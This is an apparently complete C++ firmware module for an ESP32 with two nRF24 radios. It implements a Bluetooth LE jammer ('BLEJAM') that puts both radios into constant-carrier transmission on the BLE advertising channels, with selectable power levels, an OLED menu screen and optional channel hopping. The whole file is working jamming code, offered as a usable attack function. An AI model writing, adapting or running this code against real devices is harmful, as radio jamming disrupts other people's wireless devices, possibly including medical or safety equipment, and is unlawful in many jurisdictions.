#include "attacks/blejam.h"

#include "utils/display.h"
#include "utils/radio.h"
#include <RF24.h>
#include <WiFi.h>
#include <esp32-hal-bt.h>

namespace
{
    constexpr rf24_pa_dbm_e POWER_LEVELS[] = {
        RF24_PA_MIN,
        RF24_PA_LOW,
        RF24_PA_HIGH,
        RF24_PA_MAX};
    constexpr const char *POWER_NAMES[] = {"MIN", "LOW", "HIGH", "MAX"};
    constexpr int POWER_LEVEL_COUNT =
        sizeof(POWER_LEVELS) / sizeof(POWER_LEVELS[0]);

    int selectedPower = 1; // Start at LOW
    bool radio1Connected = false;
    bool radio2Connected = false;
    bool blejamActive = false;

    wifi_mode_t previousWifiMode = WIFI_MODE_NULL;
    bool previousBluetoothRunning = false;

    // Test mode: lock both radios on fixed channels so you can verify the
    // carrier with a spectrum analyzer / SDR. Set to false for channel hopping.
    constexpr bool TEST_FIXED_CHANNEL = true;

    // BLE advertising channels map to nRF24 channels 2, 26, 80.
    constexpr uint8_t BLE_ADV_CH[] = {2, 26, 80};
    constexpr uint8_t BLE_ADV_CH_COUNT = sizeof(BLE_ADV_CH) / sizeof(BLE_ADV_CH[0]);
    constexpr uint32_t HOP_INTERVAL_US = 200;

    // Current channel for each radio. In fixed mode, radio1 sits on the first
    // BLE advertising channel and radio2 on the last, so together they cover
    // both ends of the band.
    uint8_t ch1 = BLE_ADV_CH[0];               // 2
    uint8_t ch2 = BLE_ADV_CH[BLE_ADV_CH_COUNT - 1]; // 80

    void apply_power()
    {
        if (radio1Connected)
            radio1.setPALevel(POWER_LEVELS[selectedPower]);
        if (radio2Connected)
            radio2.setPALevel(POWER_LEVELS[selectedPower]);
    }

    void draw_power_screen()
    {
        display.clearDisplay();
        display.setTextSize(1);
        display.setTextColor(SH110X_WHITE);
        display.setCursor(3, 3);
        display.print(F("BLEJAM"));
        display.setCursor(96, 3);
        display.print(F("POWER"));
        display.drawFastHLine(0, 13, SCREEN_WIDTH, SH110X_WHITE);

        display.setCursor(8, 17);
        display.print(F("R1:"));
        display.print(radio1Connected ? F("OK") : F("FAIL"));
        display.setCursor(66, 17);
        display.print(F("R2:"));
        display.print(radio2Connected ? F("OK") : F("FAIL"));

        display.drawRoundRect(8, 29, 112, 23, 3, SH110X_WHITE);
        display.setTextSize(2);
        if (radio1Connected || radio2Connected)
        {
            display.setCursor(43, 32);
            display.print(POWER_NAMES[selectedPower]);
        }
        else
        {
            display.setCursor(16, 32);
            display.print(F("NO RADIO"));
        }

        display.setTextSize(1);
        display.drawFastHLine(0, 54, SCREEN_WIDTH, SH110X_WHITE);
        display.setCursor(4, 57);
        display.print(F("UP/DN change  OK back"));
        display.display();
    }

    void configure_rf(RF24 &radio, uint8_t channel)
    {
        radio.setAutoAck(false);
        radio.stopListening();
        radio.setRetries(0, 0);
        radio.setPALevel(POWER_LEVELS[selectedPower], true);
        radio.setDataRate(RF24_2MBPS);
        radio.setCRCLength(RF24_CRC_DISABLED);
        radio.setChannel(channel);
    }

    // Enter constant-carrier mode on a radio (jamming).
    void start_carrier(RF24 &radio, uint8_t channel)
    {
        radio.powerUp();
        configure_rf(radio, channel);
        radio.startConstCarrier(POWER_LEVELS[selectedPower], channel);
    }

    void stop_carrier(RF24 &radio)
    {
        radio.stopConstCarrier();
        radio.powerDown();
    }

} // namespace

void init_blejam()
{
    selectedPower = 1;

    // init_radio1()/init_radio() are idempotent enough to call again; they
    // re-begin the SPI bus and re-issue powerDown(). If you already called
    // check_radios_at_boot() in setup(), these will simply re-verify.
    radio1Connected = init_radio1();
    radio2Connected = init_radio();

    // If only one radio is present, degrade gracefully: put the working one
    // on the middle advertising channel instead of locking it on an edge.
    if (radio1Connected && !radio2Connected)
        ch1 = BLE_ADV_CH[1];
    else if (!radio1Connected && radio2Connected)
        ch2 = BLE_ADV_CH[1];
    else
    {
        ch1 = BLE_ADV_CH[0];
        ch2 = BLE_ADV_CH[BLE_ADV_CH_COUNT - 1];
    }

    Serial.print("BLEJAM init: R1=");
    Serial.print(radio1Connected ? "OK" : "FAIL");
    Serial.print(" R2=");
    Serial.println(radio2Connected ? "OK" : "FAIL");

    draw_power_screen();
}

void change_blejam_power(int direction)
{
    if (direction > 0)
        selectedPower = (selectedPower + 1) % POWER_LEVEL_COUNT;
    else if (direction < 0)
        selectedPower = (selectedPower + POWER_LEVEL_COUNT - 1) % POWER_LEVEL_COUNT;

    apply_power();

    // Re-enter carrier mode so the new PA level actually takes effect.
    if (blejamActive)
    {
        if (radio1Connected)
            radio1.startConstCarrier(POWER_LEVELS[selectedPower], ch1);
        if (radio2Connected)
            radio2.startConstCarrier(POWER_LEVELS[selectedPower], ch2);
    }

    draw_power_screen();
}

void start_blejam()
{
    if (blejamActive)
        return;

    if (!radio1Connected && !radio2Connected)
    {
        Serial.println("BLEJAM not started: no nRF24 detected");
        draw_power_screen();
        return;
    }

    previousWifiMode = WiFi.getMode();
    previousBluetoothRunning = btStarted();

    if (previousWifiMode != WIFI_MODE_NULL)
        WiFi.mode(WIFI_MODE_NULL);
    if (previousBluetoothRunning)
        btStop();

    if (radio1Connected)
    {
        start_carrier(radio1, ch1);
        Serial.print("R1 carrier started on ch ");
        Serial.println(ch1);
    }

    if (radio2Connected)
    {
        start_carrier(radio2, ch2);
        Serial.print("R2 carrier started on ch ");
        Serial.println(ch2);
    }

    blejamActive = true;
}

void perform_blejam()
{
    if (!blejamActive || TEST_FIXED_CHANNEL)
        return; // Carrier stays locked; hop logic skipped for testing.

    static uint32_t lastHop = 0;
    const uint32_t now = micros();
    if (now - lastHop < HOP_INTERVAL_US)
        return;
    lastHop = now;

    if (radio1Connected)
    {
        ch1 = (ch1 == BLE_ADV_CH[0]) ? BLE_ADV_CH[1] :
              (ch1 == BLE_ADV_CH[1]) ? BLE_ADV_CH[2] : BLE_ADV_CH[0];
        radio1.setChannel(ch1);
    }

    if (radio2Connected)
    {
        ch2 = (ch2 == BLE_ADV_CH[0]) ? BLE_ADV_CH[1] :
              (ch2 == BLE_ADV_CH[1]) ? BLE_ADV_CH[2] : BLE_ADV_CH[0];
        radio2.setChannel(ch2);
    }
}

void stop_blejam()
{
    if (!blejamActive)
        return;

    if (radio1Connected)
        stop_carrier(radio1);
    if (radio2Connected)
        stop_carrier(radio2);

    if (previousWifiMode != WIFI_MODE_NULL)
        WiFi.mode(previousWifiMode);
    if (previousBluetoothRunning)
        btStart();

    blejamActive = false;
    Serial.println("BLEJAM stopped");
    draw_power_screen();
}